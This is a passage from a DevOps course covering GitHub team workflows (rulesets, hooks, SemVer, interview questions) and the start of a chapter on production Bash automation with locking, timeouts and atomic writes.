### E.2 Merge Strategy: Squash vs. Merge Commit (`--no-ff`) vs. Rebase

- **Squash & Merge:** Cleanest `main` history, trivial 1-commit `git revert`, guarantees PR title matches Conventional Commit. *Trade-off:* loses granular per-commit bisect history inside a big PR (solve by keeping PRs small!).
- **Merge Commit (`--no-ff`):** Preserves full individual commits + branch context. *Trade-off:* cluttered `git log --graph` on busy teams.
- **Rebase & Merge:** Linear + granular commits. *Trade-off:* requires strong discipline; breaks if any commit in the PR wasn't green.

### E.3 Monorepo vs. Polyrepo

| Factor | **Monorepo** | **Polyrepo** |
| :--- | :--- | :--- |
| **Atomic cross-service changes** | **1 PR** updates API + client + Terraform | Coordinated multi-PR dance + version skew |
| **CI complexity** | High (needs path filtering, affected-graph cache) | Low per repo |
| **Access control** | Coarse (repo-level; `CODEOWNERS` mitigates) | Granular per repo |
| **Clone/Git performance** | Needs partial clone (`--filter=blob:none`) & `reftable` at scale | Always fast |

### E.4 Client-Side Hooks vs. Server-Side CI / Rulesets

- **Hooks (`.githooks`):** Sub-second feedback while coding; **easily bypassed** (`--no-verify`).
- **CI + Rulesets:** Slower (seconds–minutes); **unbypassable** security/quality enforcement. **Best practice:** run *both* (fast subset locally, full gate in GitHub!).

---

## 3.15 Production Best Practices Checklist (Section G)

- [ ] Default branch `main` protected by a **GitHub Repository Ruleset** (PR required, ≥1–2 approvals, dismiss stale approvals on push, required status checks, block force-push & deletion, linear history).
- [ ] Release tags (`v*`) protected by a separate **Tag Ruleset** (no overwrite, no delete).
- [ ] **Push Protection + Secret Scanning** enabled org-wide; if a secret *ever* leaks, **rotate/revoke the secret FIRST**—rewriting history (`git filter-repo`) never un-exposes a key already scraped by bots!
- [ ] **`.gitattributes`** enforces LF line endings for scripts, Dockerfiles, Makefiles, and YAML across Windows/macOS/Linux.
- [ ] **SSH/GPG commit signing** enabled for production/regulated teams; `pull.ff only`, `fetch.prune true`, `merge.conflictstyle zdiff3`, `rerere.enabled true`.
- [ ] Zero large binaries/datasets/model weights inside Git (use DVC/S3/object storage/OCI registries!).
- [ ] Never run `git push --force` on shared branches—use `--force-with-lease` strictly on personal feature branches.
- [ ] Always set least-privilege `permissions: contents: read` in GitHub Actions and keep `actions/checkout@v7`+ current (fork PR hardening!).

---

<!-- SOURCE: chapters/phase_03_git_github/05_project_03_github_team_workflow.md -->

# Phase 03 (Part 5) — Industry Project 03: NexusFlow Professional GitHub Team Workflow

> **Project Directory:** `projects/phase-03-github-team-workflow/`  
> **Builds On:** Phases 01 & 02 (`nexus-toolkit` shell scripts, Nginx 1.30 configs, Spring Boot 4.2 services)  
> **Verified Baseline:** Git `2.56.1` (Git `2.98.0` / `3.0`-ready notes), **GitHub Repository Rulesets**, **`actions/checkout@v7`**

---

## 1. Business Scenario

**NexusFlow** has expanded from one engineer to an 8-person team spanning backend (Java/Spring Boot), SRE/platform (Linux/Nginx), and upcoming AI engineers (Python/FastAPI). Pushing straight to `main` from developer laptops on both Windows and Linux is no longer viable.

## 2. Business Problem

1. Direct pushes to `main` overwrite working code and skip reviews.
2. Windows checkouts convert `.sh` scripts to CRLF, breaking Linux deployments (`/usr/bin/env: 'bash\r'`).
3. Plaintext secrets, giant binary dumps, and syntax errors slip into Git history.
4. Free-form commit messages (`"fix stuff"`, `"wip2"`) make changelogs and SemVer release notes impossible.
5. Mutable release tags (`v1.0.0` force-pushed!) break audit traceability and rollback guarantees.

## 3. Project Objectives

Build a reusable, version-controlled Git & GitHub governance kit enforcing Trunk-Based Development, automated local hooks, server-side **Repository Rulesets**, `CODEOWNERS`, Dependabot, SemVer 2.0.0 release calculation, and a minimal hardened PR CI check.

## 4. Functional Requirements

| ID | Requirement | Component |
| :--- | :--- | :--- |
| FR-01 | Enforce LF line endings for scripts, YAML, configs, and Java/Python | `.gitattributes`, `.editorconfig` |
| FR-02 | Block >1 MiB files, staged secrets, and Bash/Python syntax errors locally | `.githooks/pre-commit` |
| FR-03 | Enforce Conventional Commits 1.0 subject lines (<=100 chars) | `.githooks/commit-msg` |
| FR-04 | Block accidental direct pushes to `main`/`master` | `.githooks/pre-push` |
| FR-05 | Standardize PR descriptions, bug reports, and path ownership | `.github/PULL_REQUEST_TEMPLATE.md`, `ISSUE_TEMPLATE/bug_report.yml`, `CODEOWNERS` |
| FR-06 | Protect `main` & `v*` tags via GitHub Repository Rulesets JSON | `.github/rulesets/*.json` |
| FR-07 | Automate weekly dependency updates (Actions + Maven services) | `.github/dependabot.yml` |
| FR-08 | Calculate next SemVer version & Markdown changelog from commits | `scripts/semver_bump.py` |
| FR-09 | Enforce least-privilege PR CI status check using `actions/checkout@v7` | `.github/workflows/pr-quality-gate.yml` |

## 5. Non-Functional Requirements

- **Defense-in-Depth Security:** Local hooks provide fast feedback; **server-side Rulesets + Push Protection + CI** provide unbypassable enforcement.
- **Cross-Platform:** Verified on Windows Git Bash (`2.56.1`) and portable to Ubuntu/macOS.
- **Least Privilege:** Workflow sets `permissions: contents: read`, uses `actions/checkout@v7` (Node 24 + fork-PR hardening), and avoids `pull_request_target`.

## 6. Technology Selection

- **Repository Rulesets** (superseding classic single-rule branch protection — enables layering, Evaluation mode, and tag immutability).
- **Native `.githooks` + `core.hooksPath`** (zero Node/Husky/Python dependency for basic guardrails; Phase 07/15 adds deeper CI scanners like `gitleaks` & `CodeQL`).
- **Squash-only PR merge policy** + **Conventional Commits** + **SemVer 2.0.0**.

## 7. Architecture Diagram

```mermaid
flowchart LR
    DEV["Developer Workstation (.gitattributes LF + core.hooksPath=.githooks)"]
    H1["pre-commit (size / secrets / bash -n / py_compile)"]
    H2["commit-msg (Conventional Commits 1.0)"]
    H3["pre-push (blocks direct main/master push)"]
    PR["GitHub Pull Request (Template + CODEOWNERS auto-assign)"]
    CI["GitHub Actions PR Gate (actions/checkout@v7, contents: read)"]
    RS["Repository Rulesets (2 approvals, signed commits, linear history, status check)"]
    MAIN["main (always deployable!)"]
    TAG["Signed Tag vX.Y.Z (semver_bump.py + Tag Ruleset)"]

    DEV --> H1 --> H2 --> H3 --> PR
    PR --> CI --> RS --> MAIN --> TAG
```

## 8. Architecture Explanation

- **Two-Layer Guardrails:** Client hooks catch 90% of mistakes in `< 1s` before leaving the laptop; even if someone runs `git commit --no-verify`, **GitHub Rulesets + Push Protection + `pr-quality-gate.yml`** stop the merge dead at the server!
- **Path-Based Ownership:** `.github/CODEOWNERS` routes Linux, Nginx, Firewall/VPN, and `.github/` governance edits to owning teams automatically.
- **Immutable Releases:** `release-tags-ruleset.json` blocks `deletion`, `update`, `non_fast_forward`, and unsigned tags on `refs/tags/v*`.

## 9. Infrastructure Requirements

- Git `2.34+` (for SSH commit signing; `2.45+` to experiment with `--object-format=sha256 --ref-format=reftable`), Python `3.12+`, GitHub repository (public or org/team plan for org-level rulesets & code owners), optional GitHub CLI (`gh`).

## 10. Complete Folder Structure

```text
projects/phase-03-github-team-workflow/
├── README.md
├── .gitattributes
├── .editorconfig
├── .githooks/
│   ├── pre-commit
│   ├── commit-msg
│   └── pre-push
├── .github/
│   ├── CODEOWNERS
│   ├── PULL_REQUEST_TEMPLATE.md
│   ├── dependabot.yml
│   ├── ISSUE_TEMPLATE/bug_report.yml
│   ├── rulesets/
│   │   ├── main-branch-ruleset.json
│   │   └── release-tags-ruleset.json
│   └── workflows/
│       └── pr-quality-gate.yml
├── scripts/
│   ├── setup_hooks.sh
│   └── semver_bump.py
└── tests/
    └── test_workflow.py
```

## 11. Installation Instructions

```bash
# Copy templates into target repository root (or run inside this project folder)
bash scripts/setup_hooks.sh

# Enable GitHub Repository Rulesets (requires admin token in gh CLI)
gh api --method POST repos/<owner>/<repo>/rulesets --input .github/rulesets/main-branch-ruleset.json
gh api --method POST repos/<owner>/<repo>/rulesets --input .github/rulesets/release-tags-ruleset.json
```

*(Recommended rollout: switch `"enforcement": "evaluate"` for 1 week before flipping to `"active"` so teams validate zero unintended lockouts!)*

## 12. Complete Source Code & 13. Configuration Files

All files reside verbatim under `projects/phase-03-github-team-workflow/`: `.gitattributes`, `.editorconfig`, `.githooks/{pre-commit,commit-msg,pre-push}`, `.github/{CODEOWNERS,PULL_REQUEST_TEMPLATE.md,dependabot.yml}`, `.github/ISSUE_TEMPLATE/bug_report.yml`, `.github/rulesets/*.json`, `.github/workflows/pr-quality-gate.yml`, `scripts/{setup_hooks.sh,semver_bump.py}`, and `tests/test_workflow.py`.

## 14. Step-by-Step Implementation & 15. Execution Commands

```bash
# 1. Enable hooks
bash scripts/setup_hooks.sh

# 2. Compute next SemVer tag from commit messages separated by '---'
python3 scripts/semver_bump.py --current 1.2.3 --commits-file commits.txt

# 3. Run full offline hook + governance integration test suite
python3 -m unittest discover -s projects/phase-03-github-team-workflow/tests -v
```

## 16. Testing and Validation

Verified live execution using **Git `2.56.1.windows.2`**, **GNU Bash `5.3.20`**, and **Python `3.12.10`**:

```text
OK: .githooks\commit-msg
OK: .githooks\pre-commit
OK: .githooks\pre-push
OK: scripts\setup_hooks.sh
test_commit_msg_hook ... ok
test_pre_commit_blocks_secret_and_passes_clean_file ... ok
test_pre_push_blocks_main_allows_feature ... ok
test_gitattributes_enforces_lf_for_scripts ... ok
test_pr_workflow_security_baseline ... ok
test_rulesets_json_valid_and_strict ... ok
test_semver_minor_patch_major_and_none ... ok
Ran 7 tests in 3.618s — OK
```

*(Note: `test_workflow.py` constructs its synthetic AWS-style test string at runtime so static secret scanners do not false-flag the test file itself. GitHub UI/API Ruleset import requires a live remote repo & admin `gh` session.)*

## 17. Failure Simulation Drills

1. **Simulated Secret Leak:** Stage a dummy token matching the regex pattern and run `git commit` → `pre-commit` blocks immediately before entering object storage.
2. **Non-Conventional Commit:** Attempt `git commit -m "fixed bug"` → `commit-msg` rejects with valid examples.
3. **Accidental Push to `main`:** Run `pre-push` check with `refs/heads/main` → blocked and redirected to PR workflow.
4. **Breaking Change Release Math:** Feed `feat(api)!: drop legacy field` into `semver_bump.py` against `1.2.3` → outputs `bump=major next_version=2.0.0`.

## 18. Troubleshooting

- **Hooks don't execute:** Check `git config --get core.hooksPath` (must equal `.githooks`) and executable bit (`chmod +x .githooks/*` on Linux/macOS).
- **Ruleset blocks PR forever ("Waiting for status check"):** The `context` string in `main-branch-ruleset.json` (`PR Quality Gate / lint-and-test`) must match the **exact** job check name emitted by GitHub Actions.
- **Line-ending churn after adding `.gitattributes`:** Run `git add --renormalize .` in one dedicated commit (add its SHA to `.git-blame-ignore-revs`!).

## 19. Security Implementation

- Secret regex pre-commit check + GitHub Push Protection + Secret Scanning.
- Required signed commits/tags (`required_signatures`), `required_code_owner_review`, `dismiss_stale_reviews_on_push`, `require_last_push_approval`.
- `actions/checkout@v7` + `permissions: contents: read` + Dependabot weekly updates.

## 20. Performance Optimization

- `pre-commit` scans **only staged blobs** (`git diff --cached --name-only --diff-filter=ACM -z` + `git show ":file"`), avoiding whole-repo scans and preventing false hits from unstaged working-tree edits!
- GitHub Actions `concurrency: cancel-in-progress: true` cancels obsolete PR runs on rapid pushes (cuts CI minutes/cost!).

## 21. Cost Analysis

- **Local hooks, `.gitattributes`, `semver_bump.py`:** **$0**.
- **GitHub Repository Rulesets & CODEOWNERS:** Free on public repos; org-level rulesets & private-repo protections require GitHub Team/Enterprise tiers (confirm current plan pricing on GitHub).
- **CI runner savings:** `cancel-in-progress: true` commonly trims wasted PR minutes by 20–40%.

## 22. Production Deployment Strategy

1. Copy `.gitattributes`, `.editorconfig`, `.githooks/`, `.github/` to your production repository root.
2. Run Rulesets in **`evaluate`** mode for one sprint, fix any workflow name mismatches, then flip to **`active`**.
3. Expand `.github/workflows/pr-quality-gate.yml` with Maven/pytest/Trivy/CodeQL gates in **Phases 06, 07, and 15**.

## 23. Final Deliverables

Complete, tested team workflow kit under `projects/phase-03-github-team-workflow/` (`7/7` integration tests passing, `4/4` hook/script syntax checks clean).

## 24. Interview Discussion

Highlight: (1) why client hooks (`--no-verify` bypassable) must be paired with server-side **Repository Rulesets**, (2) why `pre-commit` scans the **staged index blob (`git show ":file"`)** instead of working-tree files, (3) `actions/checkout@v7` fork-PR hardening, and (4) how Git 3.0's `SHA-256` + `reftable` solve real collision and scale limits.

---

<!-- SOURCE: chapters/phase_03_git_github/06_exercises_and_interviews.md -->

# Phase 03 (Part 6) — Practical Exercises and Interview Preparation

## 3.16 Hands-On Practical Exercises (Section H)

### Beginner Exercises
1. **Inspect Git Objects:** Run `git cat-file -t`, `git cat-file -p HEAD`, and `git ls-tree HEAD` inside a test repo. Draw the `commit → tree → blob` links and prove two identical files share the **exact same blob hash**.
2. **Test Modern Git 3.0 Defaults Today:** Run `git init --object-format=sha256 --ref-format=reftable /tmp/git3-lab`, create a commit, inspect the 64-character SHA-256 commit ID and `.git/reftable/` directory!
3. **Interactive Staging (`git add -p`):** Make two unrelated edits inside one file, stage only the first hunk using `git add -p`, commit it cleanly, and confirm the second edit remains unstaged.
4. **Annotated vs. Lightweight Tags:** Create one lightweight tag and one annotated tag; inspect both with `git cat-file -t` and `git show`.

### Intermediate Exercises
5. **Interactive Rebase Cleanup:** Create 4 sloppy commits (`wip`, `typo`, `fix`, `add feature`) on a feature branch, squash/reword into 1 clean Conventional Commit via `git rebase -i HEAD~4`, and explain why `--force-with-lease` beats `--force`.
6. **Conflict Resolution with `zdiff3` & `rerere`:** Enable `merge.conflictstyle=zdiff3` and `rerere.enabled=true`, create a deliberate conflict between two branches, inspect the 3-way ancestor block (`|||||||`), resolve, abort/redo once, and watch `rerere` auto-apply your prior resolution.
7. **Cherry-Pick Hotfix Backport:** Create `release/1.0`, commit a bug fix on `main`, backport solely that fix using `git cherry-pick -x <sha>`, and verify provenance in `git log -1`.
8. **Enable Project 03 Hooks Locally:** Run `projects/phase-03-github-team-workflow/tests/test_workflow.py`, then add a new `pre-commit` rule rejecting `TODO_BLOCKER` comments and add a matching unittest case!

### Advanced Exercises
9. **Reflog Rescue Drill:** Create a commit on a feature branch, delete the branch forcefully (`git branch -D`) or run `git reset --hard HEAD~2`, recover the "lost" commit via `git reflog`, and create a rescue branch pointing to it.
10. **SSH Commit Signing End-to-End:** Configure `gpg.format=ssh` with your Ed25519 key, sign a commit and annotated tag, create an `allowed_signers` file, and verify locally with `git log --show-signature -1`!
11. **Automated SemVer Changelog Pipeline:** Feed a real `git log v1.0.0..HEAD --format=%B%n---` export into `projects/phase-03-github-team-workflow/scripts/semver_bump.py` and verify `MAJOR/MINOR/PATCH` calculation.
12. **Ruleset Rollout Drill (GitHub Test Repo):** Import `main-branch-ruleset.json` in `evaluate` mode on a throwaway GitHub repo, open a test PR with a non-owner account and failing check, inspect Rule Insights, then promote to `active`.

---

## 3.17 Interview Preparation (Section I)

### Fundamental Questions
**Q1. What are Git's four internal object types?**  
*Answer:* `blob` (raw file contents, no filename/permissions), `tree` (directory entries mapping mode+name to blobs/subtrees), `commit` (root tree hash, parent commit hash(es), author/committer, message, optional signature), and `tag` (annotated immutable tag object with tagger metadata and message).

**Q2. How does a Git branch work internally, and why is branching instant?**  
*Answer:* A branch is simply a tiny mutable reference pointer (41-byte SHA-1 or 65-byte SHA-256 text file under `.git/refs/heads/`, or an entry in the `reftable` backend) pointing to a tip commit—no file copying occurs!

**Q3. Contrast `git fetch` vs. `git pull`.**  
*Answer:* `git fetch` downloads new objects and updates remote-tracking refs (`origin/main`) safely without touching your working tree or local branch. `git pull` is `fetch` + `merge` (or `rebase`), which can surprise you with unintended merge commits—configure `pull.ff only` or `pull.rebase true`.

### Intermediate Questions
**Q4. Explain fast-forward vs. 3-way merge vs. squash merge vs. rebase.**  
*Answer:* Fast-forward moves the branch pointer forward linearly when there is no divergence. 3-way merge creates a 2-parent merge commit preserving branch topology. Squash merge collapses a PR into 1 clean commit on `main` (great for clean history & 1-commit `git revert`). Rebase replays commits onto a new base, producing new hashes and a linear DAG.

**Q5. Why must you use `git push --force-with-lease` instead of `--force`?**  
*Answer:* `--force` unconditionally overwrites the remote branch, silently wiping out teammates' commits pushed since your last fetch. `--force-with-lease` succeeds **only** if the remote ref still matches the exact commit your local tracking ref expects—otherwise it aborts safely!

**Q6. What is the advantage of GitHub Repository Rulesets over classic branch protection?**  
*Answer:* Rulesets support **multi-rule layering** (strictest combination wins), **tag protection** (`refs/tags/v*`), **`evaluate` dry-run mode**, org-wide policy enforcement, granular team/App bypass controls, and push rulesets (blocking oversized/disallowed paths before merge).

**Q7. Why did `pre-commit` fail to protect secrets in a security audit?**  
*Answer:* Client-side Git hooks run on developer machines and are trivially bypassed (`git commit --no-verify`, fresh clones without `core.hooksPath`, web UI edits). Treat hooks as **UX ergonomics**; enforce security via **server-side Push Protection, Secret Scanning, CI scanners, and Repository Rulesets**.

### Advanced & Security Questions
**Q8. What major defaults change in upcoming Git 3.0 (prepared by Git 2.98.0)?**  
*Answer:* Three defaults shift for newly initialized repos: **SHA-256** object IDs (replacing SHA-1), the **`reftable`** ref backend (eliminating case-insensitive branch collisions and scaling massive ref counts), and default branch **`main`**.

**Q9. What security flaw does `actions/checkout@v7` block by default?**  
*Answer:* **"Pwn request"** supply-chain attacks where workflows triggered by `pull_request_target` or `workflow_run` run with base-repo write tokens/secrets while checking out untrusted fork PR code. `actions/checkout@v7` (Node 24 runtime) refuses to check out fork PR refs under those triggers unless explicitly opted in via `allow-unsafe-pr-checkout: true`.

**Q10. A developer accidentally committed and pushed an AWS secret key to `main`. List the exact remediation order.**  
*Answer:* **(1) Immediately rotate/revoke the key in AWS IAM** (assume bots scraped it within seconds!). **(2)** Audit CloudTrail for unauthorized usage. **(3)** Remove from HEAD in a normal PR (and optionally rewrite history via `git filter-repo` only after team coordination if required by compliance). **(4)** Enable GitHub Push Protection + pre-commit hook + switch to short-lived **OIDC** federation (Phase 07!).

### Scenario-Based & Troubleshooting Questions
**Q11. Scenario: A teammate accidentally ran `git reset --hard HEAD~3` before pushing. Is their work gone?**  
*Answer:* **No!** Committed snapshots remain inside `.git/objects` and referenced by **`git reflog`** (usually 30–90 days until `git gc` expires them). Recover with `git reflog`, spot the pre-reset commit hash, and run `git branch recovery <sha>` (or `git reset --hard <sha>`). *(Note: unstaged working-tree edits that were NEVER committed cannot be rescued by reflog!)*

**Q12. Scenario: A bash script committed on Windows fails on Ubuntu CI with `/usr/bin/env: 'bash\r': No such file or directory`. Why and how do you fix it permanently?**  
*Answer:* Windows checked out/saved the file with CRLF (`\r\n`) endings; the Linux kernel passes `bash\r` to `env`. Fix permanently by committing `.gitattributes` (`*.sh text eol=lf`), running `git add --renormalize .`, and adding the normalize commit SHA to `.git-blame-ignore-revs`.

**Q13. Scenario: Why shouldn't an AI team commit a 2 GB `.safetensors` model file or 500 MB training CSV into Git?**  
*Answer:* Git clones entire history blobs—every developer and CI runner downloads 2 GB per change, bloating `.git/` exponentially and hitting GitHub's hard 100 MB file limit. Keep **code, schemas, configs, prompts, and hash pointers** in Git; store datasets/weights in **S3/object storage, DVC, or Hugging Face Hub** (Phase 16).

**Q14. Scenario: `main` breaks intermittently even though every PR individually passed CI before merging. How do you eliminate this?**  
*Answer:* Enable **strict status checks ("require branches to be up to date")** for small teams, or **GitHub Merge Queue** for larger teams—Merge Queue speculatively tests PRs *combined* on top of the queued `main` before advancing the ref!

### Architecture Design Question
**Q15. Design the Git & GitHub strategy for a 60-engineer organization building Spring Boot microservices, a React UI, Terraform modules, and FastAPI/ML services.**  
*Answer:* (1) **Repo layout:** Domain-grouped polyrepos or structured monorepo with path-filtered CI + partial clone (`--filter=blob:none`). (2) **Branching:** Trunk-Based Development + feature flags + squash-merge Conventional Commits + automated SemVer releases/changelogs (`release/*` branches only for strict LTS customer contracts). (3) **Governance:** Org-level Repository Rulesets (2 approvals, `CODEOWNERS` for prod/IAM/infra, required CI checks, Merge Queue, signed commits & immutable `v*` tag rulesets), Push Protection + Dependabot + `actions/checkout@v7`+. (4) **Data/AI boundary:** Strict 1 MiB–5 MiB file-size guardrails; datasets/models tracked externally via DVC/MLflow/S3; evaluation configs and prompt templates versioned right alongside code.

---

<!-- SOURCE: chapters/phase_03_git_github/07_phase03_summary_and_references.md -->

# Phase 03 Summary, Checkpoints, and Handoff to Phase 04

## Topics Covered (All 20 of 20 Completed)

| # | Topic | Section |
| :---: | :--- | :---: |
| 1–2 | Git Architecture & Internals (`blob`/`tree`/`commit`/`tag`, **SHA-256** & **reftable** for Git 3.0) | 3.1 |
| 3–4 | Working Dir, Staging Area (`git add -p`), Atomic & Conventional Commits, SSH Signing | 3.2 |
| 5–6 | Branching (ref pointers) & Merging (FF, `--no-ff`, Squash, Rebase merge) | 3.3 |
| 7–8 | Rebasing (`rebase -i`, `--force-with-lease`, Golden Rule) & Cherry-Picking (`-x`) | 3.4 |
| 9–10 | Conflict Resolution (`zdiff3`, `rerere`, `reflog` rescue) & Tags (lightweight/annotated/signed) | 3.5–3.6 |
| 11–12 | GitFlow vs Trunk-Based Development (DORA metrics, feature flags) | 3.7 |
| 13–14 | Pull Requests (sizing, stacked PRs, draft PRs) & Code Reviews (`CODEOWNERS`) | 3.8 |
| 15 & 19 | **GitHub Repository Rulesets**, Push Protection, Dependabot, `.gitattributes` LF rules | 3.9 |
| 16 | Client & Server Git Hooks (`core.hooksPath`, `pre-commit`, `commit-msg`, `pre-push`) | 3.10 |
| 17–18 | Semantic Versioning 2.0.0 & Release Management (changelogs, immutable `v*` tags) | 3.11 |
| 20 | GitHub Actions Introduction (**`actions/checkout@v7`** fork-PR hardening → Phase 07 bridge) | 3.12 |

## Teaching Standard Checklist (A–I)

- [x] **A. Fundamentals** — DAG, object model, staging, reflog, SemVer, DORA linkage
- [x] **B. Architecture** — 4 Mermaid diagrams (4-area + object DAG, merge strategies, TBD vs GitFlow, Project 03 PR/Ruleset pipeline)
- [x] **C. Technical Implementation** — Git 2.56.1/2.98.0 verified configs, hooks, Rulesets JSON, SemVer CLI, PR workflow
- [x] **D. Industry-Level Application** — startup → FinTech → monorepo → AI/ML binary boundary
- [x] **E. Trade-Off Analysis** — TBD vs GitHub Flow vs GitFlow, merge strategies, monorepo vs polyrepo, hooks vs server CI
- [x] **F. Troubleshooting** — `zdiff3`, `rerere`, `reflog`, CRLF `bash\r`, leaked secret rotation order, Merge Queue
- [x] **G. Production Best Practices** — Rulesets, Push Protection, SSH signing, least-privilege `actions/checkout@v7`
- [x] **H. Practical Exercises** — 12 graded drills (4 beginner, 4 intermediate, 4 advanced)
- [x] **I. Interview Preparation** — 15 detailed Q&A (fundamental through architecture design)

## Project 03 Deliverables

- **Project:** *NexusFlow Team GitHub Workflow* (`projects/phase-03-github-team-workflow/`)
- **Artifacts:** `.gitattributes`, `.editorconfig`, 3 executable `.githooks/*`, PR/Issue templates, `CODEOWNERS`, `dependabot.yml`, 2 Repository Ruleset JSON definitions, hardened PR workflow (`actions/checkout@v7`), `setup_hooks.sh`, `semver_bump.py`, and passing integration test suite (`7/7 OK`).
- **Dependency Handoff to Phase 04:** With Linux (01), Networking/Nginx (02), and Git/GitHub governance (03) complete, **Phase 04 (Bash, Python and Infrastructure Automation)** scales host automation into an API-capable, JSON/YAML-processing **server maintenance & backup toolkit**!

## Ready for Next Phase

When you are ready to proceed, reply:

```text
CONTINUE TO PHASE 04
```

---

<!-- SOURCE: chapters/phase_04_automation/01_part1_bash_deep_dive.md -->

# Phase 04 — Bash, Python and Infrastructure Automation

> **Verified Phase 04 Baseline (December 2026):**  
> **GNU Bash:** `5.3.x` (Ubuntu 26.04 ships `5.3.9`; local validator `5.3.20`) / `5.2.x` portable subset  
> **Python & Tooling:** **Python 3.14.x / 3.13.x** (local validator `3.12.10` stdlib-compatible), **`uv` `0.13.x`**, **`ruff` `0.17.8`**, `pytest`, `httpx`, `PyYAML`  
> **Phase Project:** `projects/phase-04-automation-toolkit/` — *NexusFlow Automated Server Maintenance & Backup Toolkit*

---

## 4.1 Bash Scripting Deep Dive (Topics 1–10)

### A. Fundamentals

Phase 01 introduced the safe Bash starter template. Here we master the full **production Bash automation toolkit**—focusing on *reliability under adversarial input* (spaces, missing vars, partial failures, signals, and retries).

```mermaid
flowchart LR
    IN["CLI Flags / Env / Config"] --> PARSE["Validation & Defaults (${var:?}, regex)"]
    PARSE --> LOCK["Single-Instance Lock (flock)"]
    LOCK --> EXEC["Core Ops (functions, arrays, subprocesses)"]
    EXEC -- "success" --> ATOM["Atomic Write (mktemp -> mv)"]
    EXEC -- "error / signal" --> TRAP["ERR / EXIT Trap (cleanup + structured log)"]
    ATOM --> EXIT["Deterministic Exit Code (0/1/2/3)"]
    TRAP --> EXIT
```

### B. Variables, Parameter Expansion, Operators, and Conditions (Topics 2–4)

| Expression | Meaning | Production Example |
| :--- | :--- | :--- |
| `${VAR:-default}` | Use `default` if unset or empty | `ENV="${APP_ENV:-staging}"` |
| `${VAR:?err msg}` | **Abort immediately** with message if unset/empty | `: "${BACKUP_DIR:?BACKUP_DIR must be set}"` |
| `${VAR#prefix}` / `${VAR##*/}` | Strip shortest / longest prefix | `name="${path##*/}"` (faster than `basename`!) |
| `${VAR%suffix}` / `${VAR%.*}` | Strip shortest / longest suffix | `stem="${file%.tar.gz}"` |
| `${VAR//old/new}` | Replace all occurrences | `safe="${raw// /_}"` |
| `${#ARR[@]}` | Element count of array | `(( ${#items[@]} == 0 )) && exit 0` |

**Operators & Conditions:**
- **Strings / files:** always use **`[[ ... ]]`** (no word splitting, supports `==` glob and `=~` ERE regex!):
  - `[[ -f "${p}" && -r "${p}" ]]` (regular readable file), `[[ -d "${p}" ]]` (directory), `[[ -s "${p}" ]]` (non-empty file), `[[ -L "${p}" ]]` (symlink).
- **Integer math & comparisons:** always use **`(( ... ))`** (`==`, `!=`, `<`, `<=`, `>`, `>=`): `(( retries >= max_retries ))`. *Remember: `(( 0 ))` returns exit status `1`, which triggers `set -e` if unguarded!*

### C. Loops, Functions, Arrays, and File Operations (Topics 5–8)

```bash
#!/usr/bin/env bash
set -Eeuo pipefail
IFS=$'\n\t'

# Indexed & associative arrays
readonly -a TARGETS=("order-service" "catalog-service" "nginx")
declare -A PORTS=( [order-service]=8081 [catalog-service]=8083 [nginx]=443 )

# Function using `local` + nameref (Bash 4.3+) to avoid global side effects
add_unique() {
  local -n _arr="$1"
  local val="$2" item
  for item in "${_arr[@]+"${_arr[@]}"}"; do
    [[ "${item}" == "${val}" ]] && return 0
  done
  _arr+=("${val}")
}

# Safe line-by-line file read (preserves spaces & trailing line without newline!)
read_targets_file() {
  local file="$1" line
  while IFS= read -r line || [[ -n "${line}" ]]; do
    [[ "${line}" =~ ^[[:space:]]*(#|$) ]] && continue
    printf 'target=%s\n' "${line}"
  done < "${file}"
}

# Atomic config write (readers NEVER see a half-written truncated file!)
atomic_write() {
  local dest="$1" content="$2" tmp
  tmp="$(mktemp "${dest}.XXXXXX")"
  printf '%s\n' "${content}" > "${tmp}"
  chmod 0644 "${tmp}"
  mv -f -- "${tmp}" "${dest}"
}

for svc in "${TARGETS[@]}"; do
  printf 'service=%s port=%d\n' "${svc}" "${PORTS[${svc}]}"
done
```

> **Bash 5.3 Performance Feature:** On Ubuntu 26.04 (`Bash 5.3+`), `${ cmd; }` executes `cmd` inside the **current shell** instead of forking a subshell—dramatically faster inside tight loops. Keep `$(cmd)` when targeting mixed `5.2`/RHEL/Ubuntu 24.04 fleets.

### D. Error Handling, Traps, and Exit Codes (Topics 9–10)

| Exit Code | Meaning | Convention |
| :---: | :--- | :--- |
| `0` | Success / OK | Probe passed, backup verified |
| `1` | Warning / General error | Nagios `WARN`, transient failure |
| `2` | Critical / Misuse | Nagios `CRIT`, invalid CLI flags |
| `126` / `127` | Not executable / Command not found | Missing `chmod +x` or wrong `PATH` (classic cron bug!) |
| `130` | `SIGINT` (`128 + 2`, `Ctrl+C`) | Operator cancelled |
| `137` | `SIGKILL` (`128 + 9`) | **OOM killer** or `kill -9` |
| `143` | `SIGTERM` (`128 + 15`) | Graceful `systemctl stop` |

**Remember the Phase 01 Trap Rule:** Always declare temporary paths referenced inside `trap cleanup EXIT` at **global scope** (`TMP_FILE=""`), *never* as `local` inside `main()`.

---

<!-- SOURCE: chapters/phase_04_automation/02_part2_process_logs_cron_automation.md -->

# Phase 04 (Part 2) — Process Automation, Log Management, and Scheduled Execution

## 4.2 Process Automation (Topic 11)

Reliable automation controls **concurrency, timeouts, and zombies**:
- **Single-instance locking (`flock`):** Prevents overlapping cron/manual executions from corrupting backups or exhausting CPU.
- **Bounded timeouts (`timeout`):** Wrap hung `curl`, `rsync`, or SSH calls (`timeout --signal=TERM --kill-after=10s 120s rsync ...`) so one wedged server never blocks a fleet job forever.
- **Safe parallel fan-out (`xargs -P`):** Run independent read-only checks across hosts concurrently without writing brittle background-PID logic.

```bash
#!/usr/bin/env bash
# Single-instance backup wrapper with timeout and bounded retention cleanup
set -Eeuo pipefail

LOCK_FILE="/run/lock/nexus-backup.lock"
exec 9>"${LOCK_FILE}"
if ! flock -n 9; then
  printf 'Another backup instance is already running — exiting cleanly.\n' >&2
  exit 0
fi

# Bounded execution timeout (SIGTERM at 300s, SIGKILL 15s later if stuck)
timeout --signal=TERM --kill-after=15s 300s \
  rsync -a --delete /srv/nexus-data/ /var/backups/nexus-stage/
```

## 4.3 Log Management & Structured Automation Logs (Topic 12)

Automation that runs unattended at 03:00 must emit **machine-parseable, correlated, secret-safe logs**:
- **Log to `stderr`, data to `stdout`:** Allows downstream pipes (`tool --json | jq '.status'`) to never choke on `[INFO]` messages.
- **Structured JSON lines (`ts`, `level`, `job`, `run_id`, `duration_ms`, `msg`):** Directly queryable in Loki/CloudWatch/Elasticsearch (Phase 14!).
- **Syslog/journald integration:** Use `logger -t nexus-maint -p local0.info` or `systemd` `StandardOutput=journal`.
